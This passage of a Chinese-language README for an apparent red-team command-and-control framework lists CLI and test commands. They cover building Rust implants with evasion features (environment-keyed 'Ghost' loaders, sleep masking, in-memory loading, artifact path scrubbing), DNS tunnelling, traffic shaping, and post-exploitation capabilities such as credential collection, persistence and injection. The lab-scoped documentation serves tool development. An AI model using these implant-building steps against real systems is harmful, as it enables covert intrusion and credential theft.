./bin/c2ctl webhook deliveries --state dead
./bin/c2ctl webhook redeliver <delivery_id>
./bin/c2ctl webhook delete <subscription_id>

# 接收端验签（timestamp/body 为请求头与原始请求体）：
#   expected = "sha256=" + hex(HMAC_SHA256(secret, timestamp + "." + body))
#   compare with X-CyberStrike-Signature; headers also include X-CyberStrike-Timestamp/Delivery/Event

go test ./internal/server -run 'TestWebhook' -count=1 -v
go test ./internal/server -run 'TestWebhook' -count=1 -race
```

## P1/M13 OOB 外部对象存储后端快速验证

```bash
# 启动时启用 S3 兼容 OOB 分片存储（敏感密钥建议用环境变量，不落命令行历史）
export CYBERSTRIKE_OOB_S3_ACCESS_KEY=minioadmin
export CYBERSTRIKE_OOB_S3_SECRET_KEY=minioadmin
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --oob-s3-endpoint http://127.0.0.1:9000 --oob-s3-bucket cyberstrike-oob \
  --oob-s3-region us-east-1 --oob-s3-prefix cs/oob --oob-s3-path-style=true
# 启动日志应出现 oob_backend=s3；不配置 --oob-s3-endpoint 时保持本地 Hub（oob_backend=local）

# 生成 OOB offer 并观察 307 直传（Workhorse 自动 PUT /oob/<id>/<idx> 跟随预签名 URL 上传密文）
./bin/c2ctl sessions ls                  # 让大结果任务（> --oob-handoff-bytes 或 prefer_oob listener）触发 OOB 交接
curl -s http://127.0.0.1:7446/api/web/data-plane -H "Authorization: Bearer <token>" | grep -E 'oobUsage|remote|backend'
# 大结果任务完成后在 S3 桶中仅见 XChaCha20-Poly1305 密文分片，任务结果提交后远端对象自动删除

go test ./internal/oob -run 'TestS3|TestPersistent' -count=1 -v
go test ./internal/server -run TestStartWithOOBFS3 -count=1 -v
go test ./implant/workhorse -run 'TestBlobOutboxOOB' -count=1 -v
```

## P1/M13 字节码 VM 执行轨道快速验证

```bash
# 1) 编写受限 DSL 源码（function main(params) { ... }，无宿主/IO/syscall 调用）
cat > sample.c <<'EOF'
function main(params) {
  let total = 0;
  for (let i = 0; i < params.count; i++) {
    if (i % 2 == 0) { total = total + i; } else { total = total - 1; }
  }
  return {"sum": total, "host": params.host};
}
EOF
./bin/c2ctl bytecode lint --file sample.c
./bin/c2ctl bytecode compile --file sample.c --out module.csb --json > compile.json
./bin/c2ctl bytecode disasm --file module.csb

# 2) 通过任务面执行（先由模块编译结果构造 params JSON：bytecode_base64 + params + max_steps）
./bin/c2ctl run <session_id> linux.bytecode --params-json '{"bytecode_base64":"...","params":{"count":5,"host":"box"},"max_steps":5000}' --wait

# 3) Web 编译/lint（operator API，POST JSON；严格字段校验）
curl -s -X POST http://127.0.0.1:7446/api/web/bytecode/lint \
  -H "Authorization: Bearer <token>" -H 'Content-Type: application/json' \
  -d '{"source":"function main(params){return params.x + 1;}"}'
curl -s -X POST http://127.0.0.1:7446/api/web/bytecode/compile \
  -H "Authorization: Bearer <token>" -H 'Content-Type: application/json' \
  -d '{"source":"function main(params){return params.x + 1;}","max_steps":10000,"disassemble":true}'

go test ./internal/bytecode ./internal/capability -count=1 -v
go test ./implant/workhorse -run 'TestBytecodeVM' -count=1 -v
go test ./internal/server -run 'TestWebBytecode' -count=1 -v
```

## M12/P0 Job、BOF 隔离、Payload diff 与动态补全快速验证

```bash
# 长任务 Job：PTY / 端口转发在线时列出并取消（Web 会话工作台「作业」页签同步展示）
./bin/c2ctl jobs list [--session <id>] [--kind pty|tunnel_forward|tunnel_reverse] [--all]
./bin/c2ctl jobs kill <job_id> --reason operator_cancel

# BOF 崩溃隔离：每次 linux.bof 在子进程执行；可选 timeout_ms（默认 30000，上限 600000）
./bin/c2ctl run <session_id> linux.bof --param path=bof.o --param timeout_ms=5000 --wait

# Payload Store 版本/血缘与结构 diff
./bin/c2ctl payloads                                   # 含 VERSION/PARENT/ORIGIN/SIZE
./bin/c2ctl payloads show <payload_id> [--json]
./bin/c2ctl payloads diff <from_payload_id> <to_payload_id> [--json]

# 动态补全与参数提示（Cobra completion 命令自动可用）
./bin/c2ctl completion bash > /tmp/c2ctl.bash       # 或 zsh/fish/powershell
./bin/c2ctl capabilities show linux.process_control
./bin/c2ctl run <session_id> linux.process_control --params-help
./bin/c2ctl __complete run ""                        # 动态补全 session id / capability id / --param key=

go test ./internal/server -run 'TestJobManager|TestPayloadVersionLineageAndDiff|TestWebReportEndpoints' -count=1 -v
go test ./implant/workhorse -run 'TestBOFIsolated' -count=1 -v
go test ./cmd/c2ctl -count=1 -v
go test ./internal/server -run TestEmbeddedWebWorkbenchAssetsAndCSP -count=1 -v
```

## M12/P0 DNS 隧道、塑形 DSL、TLS 指纹与报告快速验证

```bash
# DNS TXT 隧道：动态 DNS listener（UDP+TCP 同端口），或启动时 --implant-dns-addr 127.0.0.1:5353
./bin/c2ctl listener create --name dns-lab --protocol dns --url 127.0.0.1:5353/t.example.com \
  --scope 10.0.0.0/8 --vrf vrf-lab
./bin/c2ctl build --listener <listener_id> --out dns-agent.exe   # 监听器 URL 为 dns://... 即自动嵌入
# 可选 Teamserver 启动参数：--implant-dns-addr 0.0.0.0:5353 --implant-dns-ttl 0 --implant-dns-qps 50 --implant-dns-burst 100

# 塑形 DSL：校验/试运行/对比（支持 transforms、json/form/template/raw/header/cookie/query 放置与随机路由）
./bin/c2ctl profile lint --file profile-v2.json
./bin/c2ctl profile dry-run --file profile-v2.json --compare profile-v1.json

# TLS 指纹（JSON：alpn/min_version/max_version/cipher_suites/curves/server_name/disable_session_tickets/disable_http2）
./bin/c2ctl build --listener <listener_id> --out tls-agent.exe --tls-fingerprint tls-fingerprint.json
./bin/c2ctl implant enroll --listener <listener_id> --out implant.json --tls-fingerprint tls-fingerprint.json

# 报告：Markdown/JSON/HTML/ATT&CK Navigator（HTML 可浏览器打印为 PDF）
./bin/c2ctl report --format html --out report.html
./bin/c2ctl report --format navigator --out attack-navigator-layer.json
# Web：顶栏报告按钮下载 HTML（当前 VRF 过滤）；或 GET /api/web/report?format=html|md|json|navigator&vrf=

go test ./internal/dnstunnel ./internal/gateway ./internal/shaping ./internal/provision ./internal/report ./internal/server ./implant/workhorse -count=1 -v
go test ./internal/server -run 'TestGatewayDNS|TestListenerCreateDNS|TestWebReportEndpoints|TestEmbeddedWebWorkbenchAssetsAndCSP' -count=1 -v
go test ./implant/workhorse -run 'TestPostDNS|TestHTTPCarrierAppliesTLSFingerprint|TestTransportDriverSelection' -count=1 -v
go test ./internal/report ./internal/shaping -count=1 -v
```

## M9 流量塑形金丝雀发布快速验证

```bash
# 基线：发布 v1 并让塑形会话上线（--beacon-shaping 或 --edge-url）
./bin/c2ctl profile publish --listener <listener> --id sync --version 1 --file profiles/example-saas-telemetry.json
# 1) 双挂 + 下发 + 金丝雀探测：候选 v2 与基线同时生效，Workhorse 下一心跳探测
./bin/c2ctl profile rollout start --listener <listener> --id sync --version 2 --file /path/v2.json \
  --session <session_id> --max-failures 2 --probe-timeout 60 --drain-timeout 60
./bin/c2ctl profile rollout show <rollout_id>     # progress: 双挂边缘 → 下发字节码 → 金丝雀探测 → 正式提交
./bin/c2ctl profile rollout list --listener <listener>
# 2) 全部金丝雀探测成功后自动提交并排空基线；失败/超时自动回滚
# 也可人工提前提交/回滚
./bin/c2ctl profile rollout commit <rollout_id> --reason manual_commit
./bin/c2ctl profile rollout rollback <rollout_id> --reason manual_rollback
# Web：监听 → 流量塑形 → 「金丝雀发布」按钮或行内「金丝雀」，显示 4 步进度与错误原因
```

自动检查项：`go test ./internal/server -run TestShapingRollout -count=1 -v`、
`go test ./implant/workhorse -run TestShaping -count=1 -v`；Linux 验收环境可跑
`go test ./tests/e2e -run TestM9ShapingCanaryRollout -count=1 -v`。

## M11 规模与运维快速验证

```bash
# 命名操作员与 RBAC（需用 admin/bootstrap 会话执行管理命令；令牌只显示一次）
./bin/c2ctl operator create --name alice --role operator --project vrf-lab
./bin/c2ctl operator list
./bin/c2ctl operator rotate <operator_id>
./bin/c2ctl operator update <operator_id> --role auditor --project vrf-lab
./bin/c2ctl operator update <operator_id> --status DISABLED
./bin/c2ctl operator delete <operator_id>
# alice 可用一次性 csop_ 令牌登录 c2ctl 或 Web；仅能访问被分配的项目，auditor 只读

# 项目工作区（project id 即 VRF id；归档会阻断新监听器/植入体/包络/任务）
./bin/c2ctl project list
./bin/c2ctl project upsert --id vrf-lab --name "HVAC 演练" --color "#16a34a"
./bin/c2ctl project archive vrf-lab
./bin/c2ctl project unarchive vrf-lab

# 在线备份/校验/恢复（明文库可在线 VACUUM INTO；信封库加 --passphrase-file 在线快照，
# 或停机后 --offline 原样复制加密库）
./bin/c2ctl backup create --data-dir ./var/teamserver --out ./teamserver-backup.tar.gz
./bin/c2ctl backup verify --in ./teamserver-backup.tar.gz
./bin/c2ctl backup restore --in ./teamserver-backup.tar.gz --into ./var/teamserver-restored
# 恢复后以 --data-dir ./var/teamserver-restored 与原有令牌/口令启动即可继续使用
./bin/teamserver --data-dir ./var/teamserver-restored --operator-token devtoken

# 规模/浸泡压测基线（200 会话/5000 任务，真实任务引擎/策略与 outbox dispatcher）
go run ./cmd/soak --sessions 200 --tasks 5000 --workers 16
# 或：make soak；输出 JSON 指标，断言全量创建、0 失败且 outbox 排空

go test ./internal/backup ./internal/soak -count=1 -v
go test ./internal/server -run TestM11Project -count=1 -v
```

## SDK 与终端 TUI 快速验证

```bash
# Go SDK（含 in-process bufconn 假控制面测试：鉴权头、任务等待、事件重连）
go test ./pkg/sdk -count=1 -v
# 终端 TUI 状态机/渲染/键盘解析/事件循环（无需 TTY）
go test ./internal/tui -count=1 -v
# Python SDK（仅标准库，假 Connect-JSON/SSE HTTP 服务测试）
PYTHONPATH=sdk/python python -m unittest discover -s sdk/python/tests -v

# 真实 Teamserver（手动启动并 c2ctl login 后）
./bin/c2ctl tui                                  # 交互全屏（需 TTY）
./bin/c2ctl tui --snapshot --no-color --width 120 --height 32   # 单帧快照
# 交互键：Tab 切换焦点，1 Tasks/2 Events/3 Approvals/4 Help，e 运行能力，
# ! 强制运行（! + 能力），c 确认取消会话任务，a/d 审批，v 查看详情，/ 过滤，q 退出

# Python SDK 面向 Web Connect-JSON 端点（默认 :7446，非 gRPC :7443）
PYTHONPATH=sdk/python python -m cyberstrike login --url http://127.0.0.1:7446 --token devtoken --save
PYTHONPATH=sdk/python python -m cyberstrike sessions
PYTHONPATH=sdk/python python -m cyberstrike events --since 0 --limit 5
# 或脚本：
#   from cyberstrike import Client
#   c = Client.from_credentials()
#   c.run_task("<session_id>", "linux.whoami", {}, timeout=30, raise_on_error=True)
```

## Rust Workhorse 快速验证（Phase 1–4 完成，Phase 2 移除 Go 构建路径，Rust 为唯一植入体构建实现）

```bash
# 工具链：Rust stable（Windows GNU target）需要带 libgcc_eh 的 MinGW-w64（如 WinLibs）；
# 仅 TDM-GCC 的 libgcc 缺少 libgcc_eh 会导致 Rust 链接失败。
cargo test --manifest-path implant/workhorse-rs/Cargo.toml --locked
cargo build --release --manifest-path implant/workhorse-rs/Cargo.toml --locked

# Rust 为唯一植入体构建实现（Phase 2 已移除 Go 构建路径）：c2ctl build / BuildFactory /
# Web build & preflight 仅构建 Rust Workhorse；--implant-lang 仅接受 rust（或留空），
# --implant-lang go / CYBERSTRIKE_IMPLANT_LANG=go 会直接报错
./bin/c2ctl build --listener <listener_id> --goos windows --goarch amd64 \
  --out rust-agent.exe --sleep 1 --jitter 10
# Rust 支持 HTTP/WS/TCP/DoH/DNS/pipe 载体、代理、心跳工作时段、塑形与 Blob/OOB 大结果
# Ghost 裁剪档（--features ghost，裁剪 Pivot/RELAY/命名管道服务端与 P2P 监听）与 Windows amd64 原生 Ghost 包装：
./bin/c2ctl build --listener <listener_id> --ghost --out ghost-agent.exe
./bin/c2ctl build --listener <listener_id> --ghost-native --out ghost-native.exe
# 睡眠掩码：空闲睡眠前以 XChaCha20-Poly1305 封装客户端密钥/序列/ring 缓存并清零原始状态，唤醒恢复；
# Ghost feature 下 4 切片睡眠并在 ≥5s 时按切片轮换掩码密钥（Windows VirtualLock 锁定临时密钥）
# 自动化 Rust e2e（需 cargo 与主机链接器；默认跳过，Windows/Linux amd64 主机）：
CYBERSTRIKE_RUST_E2E=1 go test ./tests/e2e -run TestRustWorkhorseDefaultBuildSmoke -count=1 -v

# 信标级塑形（直连 HTTP/WS）与边缘 L1（HTTP/WS）：先发布监听器活跃 Profile
./bin/c2ctl profile publish --listener <listener_id> --id direct-sync --version 1 --file profiles/example-saas-telemetry.json
./bin/c2ctl build --listener <listener_id> --implant-lang rust --beacon-shaping --out rust-shaped.exe
./bin/c2ctl edge create --name edge-rs --listen 127.0.0.1:9443 --out edge-rs.json && ./bin/edge --config edge-rs.json &
./bin/c2ctl build --listener <listener_id> --implant-lang rust --edge-url https://127.0.0.1:9443 --edge-transport http --out rust-edge.exe
./bin/c2ctl build --listener <listener_id> --implant-lang rust --edge-url https://127.0.0.1:9443 --edge-transport ws --out rust-edge-ws.exe
# 塑形金丝雀：Rust 支持 STAGE/COMMIT/ROLLBACK 指令与探测上报，可用 profile rollout start 自动提交/回滚
# Pivot/P2P/PTY：c2ctl portfwd（本地/反向）、c2ctl pty（Windows ConPTY）、linux.p2p_listen（tcp / relay / smb pipe）已由 Rust 支持；
# 执行轨道与后渗透：linux.bytecode（纯数据 VM）、linux.bof（COFF+Beacon API+子进程崩溃/超时隔离）、linux.bof_pe（内存 PE 加载）、
# linux.token_enum/cred_collect/persist_install/persist_remove/inject/process_control/service_enum/registry_write/registry_delete/port_scan/screenshot/clipboard/token_impersonate 均已迁移
# 子植入体可用 pipe://<name> 作为载体经父植入体命名管道走 L3 RELAY
# 大结果（>256KiB）自动走 Blob 分片（SACK/重传/重连 BLOB_INIT 重同步）；监听器 --prefer-oob 或超过 --oob-handoff-bytes 时
# 服务端经 BlobInitAck 下发 OOB offer，Rust 以 XChaCha20-Poly1305 封装分片 PUT /oob/<id>/<index>（307 预签名重定向手动跟随且不转发 Bearer）

# 也可 enroll 配置后用 -config 直接运行 release 产物（用于多载体联调）
./bin/c2ctl implant enroll --listener <listener_id> --out rust.json --sleep 1 --jitter 10
./implant/workhorse-rs/target/release/workhorse.exe -config rust.json
# 支持的监听器 URL：http(s)://、ws(s)://、tcp://、doh(s)://、doh+http://、dns://host:port/suffix
# 代理：c2ctl build/implant enroll --proxy http://user:pass@host:port 或 socks5h://host:port
# 心跳工作时段/速率/遥测由服务端 HeartbeatPolicy/TrafficPolicy 下发，telemetry 每 15 分钟及首次轮询上报
go test ./... -count=1   # Go 服务端/构建回归仍保持
```

> 边界：Rust 为默认植入体，已覆盖 edge L1 / beacon shaping（HTTP/WS）、塑形金丝雀探测、Blob/OOB 大结果与 `TrafficPolicy.blob_kbps` 字节限速，Pivot/Relay/PTY（Windows ConPTY 与 Linux PTY 均已实跑）与 P2P 监听（TCP/RELAY/Windows 命名管道），Bytecode VM、BOF（COFF + Beacon API + 子进程隔离）、BOF-PE 内存加载、全部内置后渗透能力、sleepmask/VirtualLock（客户端密钥状态与 ring 缓存密封、Ghost 切片轮换、Windows `VirtualLock`）以及 `--features ghost`/`--ghost-native`（经 `internal/ghostbuild` 包装 Rust PE 核心；Ghost 档 `linux.p2p_listen` 返回不可用）。Phase 2 移除全部 Go 构建路径（`c2ctl build` / BuildFactory / Web build & preflight 仅支持 Rust，`--implant-lang go` 明确报错；`--web-build-go` 与 BuildFactory `--go` 标志删除，原生 C/ASM 模板与 Rust 构建解耦）；Phase 3 已删除 `implant/workhorse/` Go 源码/单测与 `internal/beacon/`、`internal/coffload/`，Rust 成为仓库内唯一植入体实现；`tests/e2e` 全部运行 Rust Workhorse（共享 helper 每进程构建一次 release 二进制并以 `-config` 启动）。Linux 端已在 WSL2 Ubuntu 26.04.1（内核 6.18 WSL2、Go 1.26.8、Rust 1.101.0、gcc 15.2、mingw-w64 13）实机验证：`cargo test --locked` 56 passed、`--features ghost` 51 passed、release 构建、Go 全包短测以及 `CYBERSTRIKE_RUST_E2E=1 go test ./tests/e2e -run TestRustWorkhorseDefaultBuildSmoke` Linux 原生通过。Phase 1 迁移后 `tests/e2e` 全量默认运行 Rust Workhorse：完整套件在 WSL2 实跑 **39 PASS / 0 FAIL / 4 SKIP**（Wine 未安装跳过 2 个、mingw stage0 用例跳过、opt-in smoke 跳过），耗时 1220.16s（约 20 分 20 秒，2 vCPU WSL，建议 `go test ./tests/e2e -timeout 30m` 或分段运行）；此前 Go Workhorse 基线约 11–12 分钟。

> 路径清理：`internal/rustbuild` 通过 `CARGO_ENCODED_RUSTFLAGS` 注入 `--remap-path-prefix`，把 `CARGO_HOME/registry/src/*` 与 `registry/git/checkouts/*` 映射为虚拟前缀 `cargo-registry`/`cargo-git`（保留已有 `RUSTFLAGS`/`CARGO_ENCODED_RUSTFLAGS`），并通过 Go 单测与 opt-in Rust e2e 断言校验；Windows/Linux release 载荷不再嵌入 `C:\Users\...\.cargo\registry`、`/home/.../.cargo/registry` 或 `index.crates.io` 源路径。

## 本地 Wine 运行环境

当前机器没有 root 免密权限，Wine 以用户态方式从 Kali 源提取安装：

```bash
# 已存在的本地目录（不随仓库分发）
#   ~/.local/share/cyberstrike/wine-root    # libwine/wine64/wine-common 等
#   ~/.local/share/cyberstrike/wineprefix2  # WINEPREFIX
./scripts/wine-local.sh /tmp/winhello.exe   # 运行 mingw 编译的 Windows PE
```

脚本默认使用上述路径，可用 `CYBERSTRIKE_WINE_ROOT` 覆盖。仓库里没有 Windows 二进制；
需要时用 `x86_64-w64-mingw32-gcc` 现场编译即可：

```bash
# 构建 Windows Ghost 档载荷并登记血缘
./bin/c2ctl build --listener <listener_id> --out ghost.exe --source . \
  --goos windows --goarch amd64 --ghost
./scripts/wine-local.sh ./ghost.exe &

# 重新编译 Beacon API 测试 BOF（如修改了夹具）
x86_64-w64-mingw32-gcc -c -O2 -fno-stack-protector \
  -fno-asynchronous-unwind-tables -fno-ident -mno-stack-arg-probe \
  -o tests/e2e/testdata/bof_beacon_demo.o \
  tests/e2e/testdata/bof_beacon_demo.c

# Windows Wine 端到端（未安装本地 Wine 时测试自动 skip）
go test ./tests/e2e -run TestWindowsGhostBOF -v

# 原生 C Ghost Stage-0 加载器构建与 Wine 验证（legacy 密封 PIC 模式）
./scripts/build-ghost-stage0.sh /tmp/stage0.exe
go test ./tests/e2e -run 'TestM2WindowsNamedPipeP2P|TestM2GhostStage0NativeLoader' -v
```

## 原生 Ghost Stage-0→Stage-1 链与定时睡眠加密快速验证

```bash
# 需 Windows amd64 目标与 mingw-w64 gcc（或 --ghost-cc / CYBERSTRIKE_GHOST_CC）
# 单文件 native Ghost：Stage-0 -> 内存 Stage-1 -> 解密的 Ghost 核心（Rust 唯一构建实现）
./bin/c2ctl build --listener <listener_id> --goos windows --goarch amd64 \
  --ghost-native --ghost-bind-env TARGET_ENV=winlab-123 \
  --sleep 6 --jitter 0 --out ./ghost-native.exe
# 目标环境变量不匹配/缺失时静默退出且不上线；匹配时启动核心并上线
TARGET_ENV=winlab-123 ./ghost-native.exe
./bin/c2ctl sessions ls

# 自动化（Windows 本机，编译并真实执行包装后的测试核心/篡改/绑定/旧模式加载器）
go test ./internal/ghostbuild -count=1 -v
# Rust Ghost 裁剪档（4 切片睡眠/掩码轮换/ghost stub）测试
cargo test --manifest-path implant/workhorse-rs/Cargo.toml --locked --features ghost
```

注意事项：`--ghost-bind-env` 的值只参与构建期密钥派生，不写入载荷；但会出现在
操作命令历史/进程参数中，敏感场景请自行清理 shell 历史。未指定绑定变量时使用
构建期随机 lab 主密钥（打包在 Stage-0/loader 中，仅便于实验）。Ghost 核心已改为
纯内存加载（Windows Stage-1 进程内反射 PE；Linux `--ghost-native` 通过 sealed
memfd + dlopen 同进程执行 ELF，可选 `--text-self-encrypt` 深睡核心可执行段自加密），
不再写入 `%TEMP%` 临时可执行文件。

`linux/amd64` 的 `linux.bof` 不依赖 Wine。
